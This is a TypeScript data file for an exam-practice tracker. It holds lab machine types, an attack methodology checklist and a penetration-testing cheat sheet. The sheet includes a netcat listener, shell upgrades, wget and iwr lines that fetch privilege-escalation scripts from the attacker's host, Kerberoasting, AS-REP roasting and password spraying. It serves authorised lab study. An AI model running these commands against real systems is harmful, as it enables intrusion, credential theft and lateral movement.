// CyberOps data: practice machines, the exam methodology and a command cheat sheet.
export type Status = 'todo' | 'active' | 'owned';
export type Box = {
  id: string;
  name: string;
  platform: string;
  os: 'Linux' | 'Windows' | 'AD';
  difficulty?: 'Easy' | 'Medium' | 'Hard'; // not set for the TJnull list (rate it yourself)
  tj?: boolean; // from TJnull's OSCP list
  status: Status;
  ip?: string;
  user?: boolean; // user flag captured
  root?: boolean; // root/admin flag captured
  notes: { recon?: string; foothold?: string; privesc?: string; lessons?: string };
  createdAt: number;
  ownedAt?: number;
  redoneAt?: number; // last time you redid it without notes
};

export const PLATFORMS = ['HTB', 'PG Practice', 'PG Play', 'TryHackMe', 'VulnLab', 'Other'];
export const OSES: Box['os'][] = ['Linux', 'Windows', 'AD'];
export const LEVELS: NonNullable<Box['difficulty']>[] = ['Easy', 'Medium', 'Hard'];
export const STATUS: Record<Status, { label: string; emoji: string }> = {
  todo: { label: 'To do', emoji: '⏳' },
  active: { label: 'In progress', emoji: '⚔️' },
  owned: { label: 'Owned', emoji: '🏴' },
};

/** The order an exam-style attack usually follows. Tick as you build the habit. */
export const METHOD: { phase: string; emoji: string; steps: string[] }[] = [
  {
    phase: 'Recon',
    emoji: '🔭',
    steps: [
      'Full TCP port scan',
      'Top UDP ports scan',
      'Service & version detection on open ports',
      'Note every service and version',
      'Search for known vulnerabilities of each version',
    ],
  },
  {
    phase: 'Enumeration',
    emoji: '🧭',
    steps: [
      'Web: directories, vhosts, source, robots.txt',
      'Web: tech stack, CMS and plugin versions',
      'SMB: shares, null session, users',
      'FTP / NFS / SNMP checks',
      'LDAP / Kerberos users (AD)',
      'Collect usernames and possible passwords',
    ],
  },
  {
    phase: 'Foothold',
    emoji: '🚪',
    steps: [
      'Try default and reused credentials',
      'Test the found vulnerability safely',
      'Adapt and run a public exploit',
      'Get a stable shell (upgrade TTY)',
      'Capture user flag',
    ],
  },
  {
    phase: 'Privilege escalation',
    emoji: '🧗',
    steps: [
      'Run an automated enumeration script',
      'sudo -l / SUID / capabilities (Linux)',
      'Cron jobs, writable files, PATH',
      'Privileges, services, scheduled tasks (Windows)',
      'Stored credentials and config files',
      'Kernel or missing patch as a last resort',
      'Capture root / admin flag',
    ],
  },
  {
    phase: 'Active Directory',
    emoji: '🏰',
    steps: [
      'Enumerate domain users, groups, computers',
      'AS-REP roasting / Kerberoasting',
      'Map attack paths (BloodHound)',
      'Lateral movement with found credentials',
      'Domain admin and DC flag',
    ],
  },
  {
    phase: 'Report',
    emoji: '📝',
    steps: [
      'Screenshot every flag with ip/whoami',
      'Write steps so someone can repeat them',
      'List the fix for each finding',
    ],
  },
];

/** {IP} = target, {LHOST} = your machine. Only for labs and systems you are allowed to test. */
export const CHEATS: { group: string; items: { title: string; cmd: string }[] }[] = [
  {
    group: 'Scanning',
    items: [
      { title: 'All TCP ports', cmd: 'nmap -p- --min-rate 2000 -T4 -oN all.txt {IP}' },
      {
        title: 'Versions + scripts on found ports',
        cmd: 'nmap -sC -sV -p PORTS -oN detail.txt {IP}',
      },
      { title: 'Top UDP ports', cmd: 'sudo nmap -sU --top-ports 50 {IP}' },
    ],
  },
  {
    group: 'Web',
    items: [
      {
        title: 'Directory brute force',
        cmd: 'feroxbuster -u http://{IP} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt',
      },
      {
        title: 'Virtual hosts',
        cmd: 'ffuf -u http://{IP} -H "Host: FUZZ.target.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs SIZE',
      },
      { title: 'Tech fingerprint', cmd: 'whatweb http://{IP}' },
      { title: 'WordPress scan', cmd: 'wpscan --url http://{IP} -e ap,u' },
    ],
  },
  {
    group: 'SMB & services',
    items: [
      { title: 'List shares (null session)', cmd: 'smbclient -N -L //{IP}' },
      { title: 'Shares & permissions', cmd: 'netexec smb {IP} -u "" -p "" --shares' },
      { title: 'Enum4linux', cmd: 'enum4linux-ng -A {IP}' },
      { title: 'SNMP walk', cmd: 'snmpwalk -v2c -c public {IP}' },
      { title: 'NFS exports', cmd: 'showmount -e {IP}' },
    ],
  },
  {
    group: 'Shells',
    items: [
      { title: 'Listener', cmd: 'rlwrap nc -lvnp 4444' },
      { title: 'Upgrade TTY', cmd: 'python3 -c \'import pty; pty.spawn("/bin/bash")\'' },
      { title: 'Serve files', cmd: 'python3 -m http.server 80' },
      { title: 'Download on Linux', cmd: 'wget http://{LHOST}/linpeas.sh -O /tmp/lp.sh' },
      {
        title: 'Download on Windows',
        cmd: 'iwr http://{LHOST}/winPEASx64.exe -OutFile C:\\Windows\\Temp\\wp.exe',
      },
    ],
  },
  {
    group: 'Privilege escalation',
    items: [
      { title: 'Sudo rights', cmd: 'sudo -l' },
      { title: 'SUID files', cmd: 'find / -perm -4000 -type f 2>/dev/null' },
      { title: 'Capabilities', cmd: 'getcap -r / 2>/dev/null' },
      { title: 'Windows privileges', cmd: 'whoami /priv' },
      { title: 'Windows system info', cmd: 'systeminfo' },
    ],
  },
  {
    group: 'Active Directory',
    items: [
      {
        title: 'AS-REP roast',
        cmd: 'impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip {IP} -no-pass',
      },
      { title: 'Kerberoast', cmd: 'impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip {IP} -request' },
      {
        title: 'BloodHound collect',
        cmd: 'bloodhound-python -d DOMAIN -u USER -p PASS -ns {IP} -c all',
      },
      {
        title: 'Password spray (careful: lockout)',
        cmd: 'netexec smb {IP} -u users.txt -p PASS --continue-on-success',
      },
    ],
  },
];
